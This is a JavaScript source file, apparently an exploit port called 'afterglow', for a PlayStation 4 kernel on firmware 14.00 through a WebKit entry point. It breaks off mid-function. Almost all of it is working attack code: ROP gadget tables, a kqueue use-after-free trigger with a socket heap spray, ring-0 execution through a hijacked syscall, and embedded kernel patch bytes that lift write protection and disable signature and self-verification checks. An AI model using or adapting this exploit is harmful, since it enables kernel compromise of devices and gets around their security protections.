/*
    afterglow -- PlayStation 4 kernel exploit for firmware 14.00
    Port to the raw13 host (WebKit entry), from the Lua original.

    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.gnu.org/licenses/>.

    UNTESTED IN THIS HOST. The Lua original has eight consecutive runs behind
    it inside a game process. This file has none: it has never executed. Run
    probeAfterglow() first -- it fires nothing and answers whether this process
    can carry the exploit at all.

    What the host must provide, and raw13 does:
      sc(num, ...args)      syscall, returns {lo, hi, i32}
      bufAddr(arrayBuffer)  int64 address of the backing store
      p.read1/4/8           read in this process
      p.write1/4/8          write in this process
      p.readInto(u8, at, n)
      keepAlive             array, so our buffers survive the collector
      mark(tag, detail)     log
    A way to call native code is NOT needed.
*/

import { int64 } from "./int64.js";

const S = {
  read: 3, write: 4, open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, lseek: 478, thr_self: 432,
  getpid: 20, sysctl: 202, cpuset_getaffinity: 487,
  cpuset_setaffinity: 488, dynlib_get_list: 592, dynlib_get_info: 593,
  getdirentries: 196,
};

/* offsets into the kernel image, firmware 14.00 */
const K = {
  anchor:    0x00e6c30,   /* the lock the leak hands us -- 14.02 base, auto-corrects for 14.00 */
  swap_rbp:  0x0a80f68,   /* xchg rbp,rax ; ret */
  prison0:   0x111fa18,   /* holds a pointer to prison0, so read it */
  rootvnode: 0x2136e90,
};

/* offsets into libSceLibcInternal, with the bytes that must be found there */
const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],   /* mov rsp,[rdi+0x38] ; pop rdi ; ret */
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],       /* mov [rdi],rax ; ret */
  load:   [0x0120b1, "488b07c3"],       /* mov rax,[rdi] ; ret */
  load8:  [0x057fae, "488b4008c3"],     /* mov rax,[rax+8] ; ret */
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

/* the read only tail of the libc text segment: executable already, claimed by
   no ELF header. An anonymous page stays non executable on this firmware
   however the mapping is widened, which is why this room is used at all. */
const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  sprays: 126,   /* a hard floor, one short of it never lands */
  object: 104,   /* sprayed object, falls into the 128 byte zone */
  window: 0x4000,
  entries: 420,
  stride: 0x90,
  seed: 45,
  spare: 8,
  units: 15,
  batch: 60,     /* setsockopt per rop entry */
  ceiling: 127,  /* how far up to look for a free unit */
};

/* any cdev will do: the exploit only needs a file whose operation table sits
   in kernel text. Deliberately not a socket -- the spray needs all 126 of
   those, and one short of that never lands in the right bucket. */
const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

/* 14.02 kernel patchset — 641 bytes, embedded so runPatchSet never needs
   fetch or USB.  Byte 0xC5 = 0x92 (sysVeri panic-on-suspend, 14.02). */
const PATCHSET_1402 = new Uint8Array([
  0xb9,0x82,0x00,0x00,0xc0,0x0f,0x32,0x48,0xc1,0xe2,0x20,0x89,0xc0,0x48,0x09,0xc2,
  0x48,0x8d,0x8a,0x40,0xfe,0xff,0xff,0x0f,0x20,0xc0,0x48,0x25,0xff,0xff,0xfe,0xff,
  0x0f,0x22,0xc0,0xb8,0xeb,0x04,0x00,0x00,0xbe,0xeb,0x04,0x00,0x00,0xbf,0x90,0xe9,
  0xff,0xff,0x41,0xb8,0xeb,0x00,0x00,0x00,0x66,0x89,0x81,0x43,0x7a,0x1b,0x00,0xb8,
  0xeb,0x04,0x00,0x00,0x41,0xb9,0xeb,0x00,0x00,0x00,0x41,0xba,0xeb,0x00,0x00,0x00,
  0x66,0x89,0x81,0x5c,0xcb,0x2f,0x00,0x41,0xbb,0xeb,0x00,0x00,0x00,0xb8,0x90,0xe9,
  0xff,0xff,0x66,0xc7,0x81,0xb4,0x0a,0x00,0x00,0xff,0x26,0x48,0x81,0xc2,0xf4,0x08,
  0x00,0x00,0x66,0x89,0xb1,0x53,0x7a,0x1b,0x00,0x66,0x89,0xb9,0x73,0x7a,0x1b,0x00,
  0x66,0x44,0x89,0x81,0x84,0x86,0x62,0x00,0xc6,0x81,0xcd,0x0a,0x00,0x00,0xeb,0xc6,
  0x81,0x9d,0xd7,0x2b,0x00,0xeb,0xc6,0x81,0xe1,0xd7,0x2b,0x00,0xeb,0xc6,0x81,0x5d,
  0xd8,0x2b,0x00,0xeb,0xc6,0x81,0xa1,0xd8,0x2b,0x00,0xeb,0xc6,0x81,0x4d,0xda,0x2b,
  0x00,0xeb,0xc6,0x81,0xfd,0xde,0x2b,0x00,0xeb,0xc6,0x81,0xcd,0xdf,0x2b,0x00,0xeb,
  0x66,0x44,0x89,0x89,0x6f,0x92,0x62,0x00,0xc7,0x81,0x90,0x04,0x00,0x00,0x00,0x00,
  0x00,0x00,0xc6,0x81,0xc2,0x04,0x00,0x00,0xeb,0x66,0x44,0x89,0x91,0xb9,0x04,0x00,
  0x00,0x66,0x44,0x89,0x99,0xb5,0x04,0x00,0x00,0xc6,0x81,0xc6,0x1f,0x39,0x00,0xeb,
  0x66,0x89,0x81,0x04,0x75,0x1b,0x00,0xc7,0x81,0xb8,0x7a,0x1b,0x00,0x90,0xe9,0x3c,
  0x01,0xc7,0x81,0xc0,0xe3,0x3b,0x00,0x48,0x31,0xc0,0xc3,0xc6,0x81,0xda,0xaa,0x1f,
  0x00,0x37,0xc6,0x81,0xdd,0xaa,0x1f,0x00,0x37,0xc7,0x81,0x80,0x2d,0x10,0x01,0x02,
  0x00,0x00,0x00,0x48,0x89,0x91,0x88,0x2d,0x10,0x01,0xc7,0x81,0xac,0x2d,0x10,0x01,
  0x01,0x00,0x00,0x00,0x0f,0x20,0xc0,0x48,0x0d,0x00,0x00,0x01,0x00,0x0f,0x22,0xc0,
  0x0f,0x20,0xc0,0x48,0x25,0xff,0xff,0xfe,0xff,0x0f,0x22,0xc0,0xb8,0xeb,0x48,0x00,
  0x00,0xba,0x04,0x00,0x00,0x00,0x45,0x31,0xc0,0x45,0x31,0xc9,0xbe,0x05,0x00,0x00,
  0x00,0x66,0x89,0x81,0x91,0x57,0x12,0x00,0xb8,0xeb,0x06,0x00,0x00,0xbf,0x05,0x00,
  0x00,0x00,0x66,0x89,0x81,0xd3,0x57,0x12,0x00,0x41,0xba,0x01,0x00,0x00,0x00,0x48,
  0xb8,0x41,0x83,0xbf,0xa0,0x04,0x00,0x00,0x00,0x41,0xbb,0x01,0x00,0x00,0x00,0x48,
  0x89,0x81,0xdb,0x57,0x12,0x00,0xb8,0x04,0x00,0x00,0x00,0x66,0x89,0x81,0xed,0x57,
  0x12,0x00,0xb8,0x49,0x8b,0xff,0xff,0xc7,0x81,0xe9,0x57,0x12,0x00,0x49,0x8b,0x87,
  0xd0,0xc6,0x81,0xef,0x57,0x12,0x00,0x00,0xc7,0x81,0xf6,0x57,0x12,0x00,0x49,0x8b,
  0xb7,0xb0,0x66,0x89,0x91,0xfa,0x57,0x12,0x00,0xc6,0x81,0xfc,0x57,0x12,0x00,0x00,
  0xc7,0x81,0x0e,0x58,0x12,0x00,0x49,0x8b,0x87,0x40,0x66,0x89,0xb1,0x12,0x58,0x12,
  0x00,0xc6,0x81,0x14,0x58,0x12,0x00,0x00,0xc7,0x81,0x1b,0x58,0x12,0x00,0x49,0x8b,
  0xb7,0x20,0x66,0x89,0xb9,0x1f,0x58,0x12,0x00,0xc6,0x81,0x21,0x58,0x12,0x00,0x00,
  0xc7,0x81,0x33,0x58,0x12,0x00,0x49,0x8d,0xbf,0xc0,0x66,0x44,0x89,0x81,0x37,0x58,
  0x12,0x00,0xc6,0x81,0x39,0x58,0x12,0x00,0x00,0xc7,0x81,0x3f,0x58,0x12,0x00,0x49,
  0x8d,0xbf,0xe0,0x66,0x44,0x89,0x89,0x43,0x58,0x12,0x00,0xc6,0x81,0x45,0x58,0x12,
  0x00,0x00,0xc7,0x81,0x52,0x58,0x12,0x00,0x49,0x8d,0xbf,0x00,0x66,0x44,0x89,0x91,
  0x56,0x58,0x12,0x00,0xc6,0x81,0x58,0x58,0x12,0x00,0x00,0xc7,0x81,0x5e,0x58,0x12,
  0x00,0x49,0x8d,0xbf,0x20,0x66,0x44,0x89,0x99,0x62,0x58,0x12,0x00,0xc6,0x81,0x64,
  0x58,0x12,0x00,0x00,0x66,0x89,0x81,0x6f,0x58,0x12,0x00,0xc6,0x81,0x71,0x58,0x12,
  0x00,0xff,0x0f,0x20,0xc0,0x48,0x0d,0x00,0x00,0x01,0x00,0x0f,0x22,0xc0,0x31,0xc0,
  0xc3
]);

const BOOTSTRAP =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
  + "20c0480d000001000f22c031c0c3";

const PATCHES = [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd79d, "eb",       "bzero"],
  [0x02bd7e1, "eb",       "pagezero"],
  [0x02bd85d, "eb",       "memcpy"],
  [0x02bd8a1, "eb",       "pagecopy"],
  [0x02bda4d, "eb",       "copyin"],
  [0x02bdefd, "eb",       "copyinstr"],
  [0x02bdfcd, "eb",       "copystr"],
  [0x01b7a43, "eb04",     "dlsym, first check"],
  [0x01b7a53, "eb04",     "dlsym, second check"],
  [0x01b7a73, "90e9",     "dlsym, nop and jump"],
  [0x01b7504, "90e9",     "load_prx"],
  [0x01b7ab8, "90e93c01", "dlsym, open it to every caller"],
  [0x0628684, "eb00",     "self verification"],
  [0x0628f6f, "eb00",     "delayed panic on suspend"],
];

/* ------------------------------------------------------------- the host */

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

function say(fmt) {
  host().mark("AG", fmt);
  try {
    /* probe lines go to the host too, so a console that wedges on a device
       read still leaves the whole report on the PC. They arrive out of order
       over separate keepalive requests, so each carries a sequence number to
       put the log back in the order the probe produced it. */
    if (/^\[(e|g|p|t|8|9|10|kp|rw)\]/.test(fmt)
        || /^probe /.test(fmt)
        || /JAILBREAK|defused|thread rc|pthread_create/.test(fmt)) {
      STATE.seq = (STATE.seq || 0) + 1;
      const tag = " #" + ("0000" + STATE.seq).slice(-4);
      fetch("ag_log?m=" + encodeURIComponent(fmt + tag), { keepalive: true }).catch(function () {});
    }
  } catch (e) {}
}

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }

/* The host resolves a syscall number to a libkernel stub and only ever
   scanned for its own two dozen. Ours -- open, mprotect, kqueue, kevent,
   ioctl, the dynlib pair -- are not among them, and an unresolved number
   reaches its argument marshalling as undefined. So we scan for the rest
   ourselves, with the same shape it looks for:

       48 c7 c0 <nr32>   49 89 ca   0f 05

   One pass for everything missing, not one pass per number. */
function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (!need.has(n)) continue;
    STATE.stubs[n] = base.add32(o);
    need.delete(n);
  }
  return Array.from(need);
}

function stubFor(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  return null;
}

function sc(num) {
  const a = Array.prototype.slice.call(arguments, 1);
  const t = stubFor(num);
  if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num);
  return host().callAddr(t, a);
}

function alloc(size) {
  const c = host();
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  c.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, at: c.bufAddr(ab) };
}

function rd4(at) { return host().p.read4(at) >>> 0; }
function rd8(at) { const r = host().p.read8(at); return v(r.low, r.hi); }
function wr1(at, b) { host().p.write1(at, b & 0xff); }
function wr4(at, n) { host().p.write4(at, n >>> 0); }
function wr8(at, q) { host().p.write8(at, q); }

/* p carries read1/2/4/8 and write1/2/4/8 and nothing bulk, so this walks it
   a quadword at a time and picks up the remainder by byte. */
function rdbuf(at, len) {
  const out = new Uint8Array(len);
  const pr = host().p;
  let i = 0;
  while (i + 8 <= len) {
    const q = pr.read8(plus(at, i));
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let k = 0; k < 4; k++) { out[i + k] = lo & 0xff; lo = lo >>> 8; }
    for (let k = 0; k < 4; k++) { out[i + 4 + k] = hi & 0xff; hi = hi >>> 8; }
    i += 8;
  }
  while (i < len) { out[i] = pr.read1(plus(at, i)) & 0xff; i++; }
  return out;
}

function wrbuf(at, bytes) {
  for (let i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
}

/* first n bytes of a buffer as lowercase hex, and the same for a raw address
   -- the deep probe compares read() output against the mapping byte for byte,
   so both sides have to render identically. */
function hxN(u8, n) {
  let s = "";
  for (let i = 0; i < n; i++) s += (u8[i] < 16 ? "0" : "") + u8[i].toString(16);
  return s;
}
function hxAt(at, n) { return hxN(rdbuf(at, n), n); }

function unhex(s) {
  const out = new Uint8Array(s.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
  return out;
}

function sameBytes(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

/* 64 bit quantity into a buffer, and back */
function pokeAt(buf, off, q) {
  buf.dv.setUint32(off, q.low >>> 0, true);
  buf.dv.setUint32(off + 4, q.hi >>> 0, true);
}


function wipe(buf, len) { buf.u8.fill(0, 0, len); }

function cstr(s) {
  const b = alloc(s.length + 8);
  for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
  b.u8[s.length] = 0;
  return b;
}

function splitNum(n) { return v(n % LOW, Math.floor(n / LOW)); }
function asQ(x) { return (typeof x === "number") ? splitNum(x) : x; }

/* ------------------------------------------------- machine code pad */

function codeAt(pageAt, off) {
  return {
    at: plus(pageAt, off),
    n: 0,
    reset: function () { this.n = 0; return this; },
    byte: function (b) { wr1(plus(this.at, this.n), b); this.n++; return this; },
    hex: function (s) {
      const b = unhex(s);
      for (let i = 0; i < b.length; i++) this.byte(b[i]);
      return this;
    },
    dw: function (n) {
      for (let k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
      return this;
    },
    qw: function (q) { return this.dw(q.low >>> 0).dw(q.hi >>> 0); },
    imm: function (bytes) {
      for (let i = 0; i < bytes.length; i++) this.byte(bytes[i]);
      return this;
    },
  };
}

/* ------------------------------------------------------- rop chain */

function makeChain(buf, gad) {
  return {
    buf: buf, base: buf.at, n: 0, fix: [], g: gad,

    slot: function (q) { pokeAt(this.buf, this.n * 8, asQ(q)); this.n++; return this.n - 1; },
    num: function (n) { return this.slot(asQ(n)); },
    hole: function () { return this.slot(v(0, 0)); },
    where: function (i) { return plus(this.base, i * 8); },
    gad: function (name) { return this.slot(this.g[name]); },
    point: function (hole, target) { this.fix.push([hole, target]); },

    seal: function () {
      for (let i = 0; i < this.fix.length; i++) {
        pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
      }
      this.gad("leave");
    },

    rdi: function (n) { this.gad("rdi"); return this.num(n); },
    rsi: function (n) { this.gad("rsi"); return this.num(n); },
    rdx: function (n) { this.gad("rdx"); return this.num(n); },

    /* rax <- *(rax + off), through the one deref gadget there is */
    follow: function (off) {
      const d = off - 8;
      if (d >= 0) { this.rdi(d); this.gad("add"); } else { this.rdi(-d); this.gad("sub"); }
      this.gad("load8");
    },

    save_rax: function (at) { this.rdi(at); this.gad("store"); },
    load_rax: function (at) { this.rdi(at); this.gad("load"); },

    /* copy len bytes from wherever rax points to dst, and report the slot
       that ends up holding the source address */
    grab: function (dst, len) {
      this.gad("rdi"); const h = this.hole();
      this.gad("store");
      this.gad("rsi"); const s = this.hole();
      this.point(h, s);
      this.rdx(len); this.rdi(dst); this.gad("memcpy");
      return s;
    },

    put: function (dst, src, len) {
      this.gad("rdi"); this.slot(dst);
      this.rsi(src); this.rdx(len); this.gad("memcpy");
    },
  };
}

/* ----------------------------------------------------------- a shot */

/* One attempt at the bug. Each takes a unit nobody used before: a unit an
   earlier attempt touched still carries a note from that attempt's queue, and
   freeing its clone again would leave a foreign queue pointing at dead
   memory. */
function shooter(gad) {
  const s = {
    g: gad, fired: 0, sprayed: 0, devs: [], queues: [],
    sockaddr: alloc(16),
  };
  const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1];
  for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];

  s.hold = function (path) {
    const fd = sc(S.open, cstr(path).at, 0).i32;
    if (fd >= 0) this.devs.push(fd);
    return fd;
  };

  s.take = function (build, room) {
    /* four ways to come back empty, and telling them apart matters: one is a
       spent budget, one is a refused open, one is a kernel that would not
       arm. They used to be one silent null. */
    this.why = null;
    if (this.hold("/dev/apm") < 0) {
      this.why = "the clone node refused to open, errno " + host().errno();
      return null;
    }

    /* The ceiling used to be TUNE.units. By the second shot this process is
       already holding some fifty clones of its own, so the free numbers sit
       above that -- and a search that stops at fifteen finds nothing while
       reporting "no unused unit", which is true and useless. Look further,
       and write down why the refusals came. */
    let unit = -1, watched = -1;
    const refused = [];
    for (let u = TUNE.ceiling; u >= 0; u--) {
      if (STATE.units[u]) continue;
      const fd = this.hold("/dev/apm" + u);
      if (fd >= 0) { unit = u; watched = fd; break; }
      if (refused.length < 4) refused.push(u + ":e" + host().errno());
    }
    if (unit < 0) {
      this.why = "no apm unit among 0.." + TUNE.ceiling
                 + " (" + Object.keys(STATE.units).length + " spent, refusals "
                 + refused.join(" ") + ")";
      return null;
    }
    STATE.units[unit] = true;
    this.fired++;

    const doomed = sc(S.open, cstr("/dev/apm" + unit).at, 0).i32;
    if (doomed < 0) {
      this.why = "second open of /dev/apm" + unit + " refused, errno " + host().errno();
      return null;
    }

    const q = sc(S.kqueue).i32;
    this.queues.push(q);
    const ev = alloc(32);
    const arm = function () {
      ev.dv.setUint32(0, watched >>> 0, true);
      ev.dv.setUint32(4, 0, true);
      ev.dv.setUint16(8, 0xFFFF, true);
      ev.dv.setUint16(10, 0x0001, true);
      ev.dv.setUint32(12, 0, true);
      ev.u8.fill(0, 16, 32);
      return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    };
    const armed = arm();
    if (armed !== 0) {
      this.why = "kevent would not arm on unit " + unit + ", rv=" + armed
                 + " errno " + host().errno();
      return null;
    }

    /* Everything that is not a 128 byte allocation happens before the free.
       Anything in between lets a foreign consumer take the hole first. */
    const rop = alloc(room || 0x400);
    const frame = alloc(0x100);
    wipe(frame, 0x100);
    const c = makeChain(rop, this.g);
    c.num(0);                      /* swallowed by the pop in the pivot gadget */
    build(c);
    c.seal();
    pokeAt(frame, 0x38, rop.at);

    const body = alloc(TUNE.object);
    wipe(body, TUNE.object);
    pokeAt(body, 0x38, this.g.pivot);
    pokeAt(body, 0x58, frame.at);

    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, this.sockaddr.at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);

    /* The original tapered this to TUNE.spare once sixty clones were out --
       a saving that suits a quiet game process. Here the three failures that
       reached this far all sat on a shot that had seeded eight. Seeding
       happens before the free, so it costs nothing in the window that
       decides the outcome. */
    const want = TUNE.seed;
    for (let i = 0; i < want; i++) {
      if (this.hold("/dev/apm") < 0) break;
      STATE.clones++;
    }

    const socks = [];
    for (let i = 0; i < TUNE.sprays; i++) {
      const fd = sc(S.socket, 2, 2, 0).i32;
      if (fd < 0) break;
      socks.push(fd);
    }

    /* The window: from the free to the last spray. In the Lua host each of
       these is a cheap syscall; here every one is a ROP call -- lay out a
       stack, bend a pivot cell, trip Math.expm1, put the cell back. Nothing
       may be printed inside it, so the number is only reported afterwards. */
    const hh = host();
    const stub = stubFor(S.setsockopt);
    /* One entry per batch instead of one per socket. Measured at 119 us an
       entry, 126 of them hold the hole open for 15 ms; the Lua host does the
       same work in well under one. Batches are sized to the host's rop stack
       (0x2000) -- twelve slots a call, and room for the epilogue. */
    /* How many fit in one entry is a property of the host's rop stack, not
       of this console's speed -- a slower machine wants the same answer, just
       fewer entries would help it more. The stack size is the host's own
       constant, so ask instead of assuming: build the largest batch it
       accepts, once, outside the window. */
    if (STATE.batch === undefined && hh.prepareMany && stub) {
      STATE.batch = 0;
      for (let n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
        try {
          const probeCalls = [];
          for (let i = 0; i < n; i++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
          hh.prepareMany(probeCalls);
          STATE.batch = n; break;
        } catch (e) { /* too big for its stack, try smaller */ }
      }
      say("    rop stack takes " + STATE.batch + " calls per entry");
    }
    const batch = (hh.prepareMany && hh.runPrepared && stub) ? (STATE.batch || 0) : 0;
    const fertig = [];
    if (batch) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      for (let i = 0; i < calls.length; i += batch) {
        fertig.push(hh.prepareMany(calls.slice(i, i + batch)));
      }
      /* warm the path: the first entry of a run paid 19 ms where the rest
         paid 4, and that difference has no business being inside the window */
      hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
    }

    const t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    sc(S.close, doomed);
    if (batch) {
      for (let i = 0; i < fertig.length; i++) hh.runPrepared(fertig[i]);
    } else {
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
    }
    const t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    this.window = t1 - t0;
    this.batched = batch;
    /* should the hole have stayed empty, a fresh clone drops a real pointer
       in, which makes the second arm() merely useless instead of fatal */
    for (let i = 0; i < TUNE.spare; i++) this.hold("/dev/apm");

    this.sprayed = socks.length;
    const r = arm();
    /* neutralise the kqueue immediately -- the corrupted kevent must not
       survive long enough for the kernel softclock (~10 ms tick) to process
       it asynchronously while JS scans the leak buffer.  closing the fd
       triggers kqueue_close which walks the knote list, but the knote's
       backing object is our spray body whose ops table already points at the
       ROP pivot; by the time we reach this line the chain has returned and
       the pivot is no longer in flight, so the close merely drops a stale
       reference.  the defuse loop in teardown() already guards with
       if (!f || !inHeap(f)) continue, so the closed fd is harmless there. */
    sc(S.close, q);
    for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
    say("    window " + this.window.toFixed(2) + " ms for " + socks.length
        + " setsockopt in " + (this.batched ? fertig.length : socks.length) + " entries");
    return r;
  };

  return s;
}

function ran(r) { return r !== null && r === -1; }

function qAt(buf, off) {
  return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
}

/* ----------------------------------------- ring 0 through syscall 11 */

/* The bootstrap pointed sysent[11] at a planted `jmp [rsi]`. sy_call is
   entered with rdi = thread and rsi = the argument vector, so the jump lands
   on whatever address the first argument carries.

   The original issues this with the loader's native call. A host whose
   syscall primitive takes an arbitrary number could call syscall 11 straight;
   raw13's sc() goes through a per-number stub table that has no entry for 11,
   so the two byte userland stub stays and is entered with callAddr. */
const GATE = 0x0a0, BODY = 0x0c0, OUT = 0x400, FLAG = 0x420, STAGE = 0x440;
const STAGE_MAX = 0x400;
const SIGIL = 0x600D600D;

function openRing0(roomAt) {
  const r = { at: roomAt, body: codeAt(roomAt, BODY) };
  codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  r.begin = function () { return this.body.reset(); };

  /* the gate returns the thread's value, not ours, so the body raises a flag
     of its own as its very last act and that is what we test */
  r.run = function () {
    this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
    wr4(plus(this.at, FLAG), 0);
    host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
    return (rd4(plus(this.at, FLAG)) >>> 0) === (SIGIL >>> 0);
  };

  r.out = function () { return rd8(plus(this.at, OUT)); };

  r.thread = function () {
    this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
    return this.run() ? this.out() : null;
  };

  r.base = function () {
    const c = this.begin();
    c.hex("b9").dw(0xc0000082).hex("0f32");
    c.hex("48c1e220").hex("89c0").hex("4809c2");
    c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
    return this.run() ? plus(this.out(), -0x1c0) : null;
  };

  /* rep movsb inside the write protection bracket, so the same primitive
     serves kernel data and kernel text. Only writes need the bracket, and
     every clear of it is a window in which this thread must not be
     interrupted -- so reads do not open one. */
  r.copy = function (dst, src, len, guarded) {
    const c = this.begin();
    if (guarded) c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    c.hex("48bf").qw(dst);
    c.hex("48be").qw(src);
    c.hex("48b9").qw(splitNum(len));
    c.hex("fc").hex("f3a4");
    if (guarded) c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  /* All of them in one entry, with the write protection lifted once. Several
     of these sit in the hottest routines in the kernel and the other cores
     keep running them; a patch written in its own call is a window in which
     one of them can fetch a half written instruction. */
  r.apply = function (base, list) {
    const c = this.begin();
    c.hex("48b9").qw(base);
    c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      if (bytes.length === 1) c.hex("c681");
      else if (bytes.length === 2) c.hex("66c781");
      else c.hex("c781");
      c.dw(list[i][0]).imm(bytes);
    }
    c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.read = function (at, len) {
    len = len || 8;
    if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
    return rdbuf(plus(this.at, STAGE), len);
  };

  r.read_v = function (at) {
    const s = this.read(at, 8);
    if (!s) return null;
    let lo = 0, hi = 0;
    for (let i = 3; i >= 0; i--) lo = lo * 256 + s[i];
    for (let i = 7; i >= 4; i--) hi = hi * 256 + s[i];
    return v(lo, hi);
  };

  r.write = function (at, bytes) {
    wrbuf(plus(this.at, STAGE), bytes);
    return this.copy(at, plus(this.at, STAGE), bytes.length, true);
  };

  r.write_v = function (at, q) {
    const b = new Uint8Array(8);
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256); }
    for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256); }
    return this.write(at, b);
  };

  return r;
}

/* ------------------------------------------------------ the host's state */

function isZero(q) { return !q || ((q.low >>> 0) === 0 && (q.hi >>> 0) === 0); }

/* dynlib_get_info fills the name in this sandbox and nothing else -- no
   segment array, so no base. The mappings carry their own path, so ask the
   kernel for the map instead. No blind reads, and it hands over the bounds
   of the module as well, which the host page check wants anyway. */
/* The mappings carry no path here, so identity has to come from content. We
   already know fifteen byte patterns at fixed offsets inside this module --
   that is a far stronger fingerprint than a name. The map supplies the
   bounds, so every read lands inside a mapping that exists, and only
   mappings long enough to hold the whole span are touched. */
/* The kernel walks its vm_map entries in address order and so does this
   listing, so an index here is the same index there. Kept, because the chain
   that walks the kernel side has to be told how far to go -- and going four
   times further than necessary is four times the ring 0 work on a hijacked
   stack. */
let MAPS = null;

function findLibByShape() {
  const r = { base: null, entries: 0, big: 0, first: [], note: null };
  MAPS = [];
  const pid = sc(S.getpid).i32;
  const mib = alloc(16);
  mib.dv.setInt32(0, 1, true); mib.dv.setInt32(4, 14, true);
  mib.dv.setInt32(8, 32, true); mib.dv.setInt32(12, pid, true);
  const len = alloc(8);
  len.dv.setUint32(0, 0, true); len.dv.setUint32(4, 0, true);
  let rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
  let need = len.dv.getUint32(0, true);
